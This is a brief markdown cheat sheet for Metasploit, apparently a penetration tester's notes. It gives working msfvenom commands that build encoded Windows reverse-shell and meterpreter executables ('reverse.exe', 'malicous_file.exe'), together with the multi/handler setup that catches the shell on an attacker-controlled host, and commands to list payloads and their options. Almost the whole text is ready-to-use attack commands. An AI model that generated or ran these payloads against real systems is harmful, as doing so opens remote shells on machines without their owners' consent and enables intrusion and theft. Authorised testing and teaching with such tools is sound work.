# start msfdb 
     msfdb init
     msfdb start
# msfvenom Cheatsheet.md
      export lhost=1.1.1.1 ;// our local ip
      export lport=4446 ;// use a different port!
      msfvenom -p windows/meterpreter/reverse_tcp LHOST=$lhost LPORT=$lport -e x86/shikata_ga_nai -f exe -o reverse.exe

## Examples
      msfvenom -p windows/shell_reverse_tcp LHOST=local_IP LPORT=443 -e x86/shikata_ga_nai -f exe -o malicous_file.exe

https://gist.github.com/ninp0/efd3f374725fba0427edfe63ca4953f1

## Set up the payload handler on attacker box
     $ ./msfconsole -q
     msf > use exploit/multi/handler
     msf exploit(handler) > set payload windows/meterpreter/reverse_tcp
     payload => windows/meterpreter/reverse_tcp
     msf exploit(handler) > set lhost 192.168.1.123
     lhost => 192.168.1.123
     msf exploit(handler) > set lport 4444
     lport => 4444
     msf exploit(handler) > run

## List Payloads and Grep Based on Desired Payload
     ./msfvenom -l payloads | grep shell_reverse_tcp
## List Options for a Respective Payload
     ./msfvenom -p windows/shell_reverse_tcp --list-options



## Cheat Sheet
[Cheat sheet](https://gist.github.com/ninp0/efd3f374725fba0427edfe63ca4953f1). 
[Reverse cheatsheet](https://github.com/rapid7/metasploit-framework/wiki/How-to-use-a-reverse-shell-in-Metasploit)
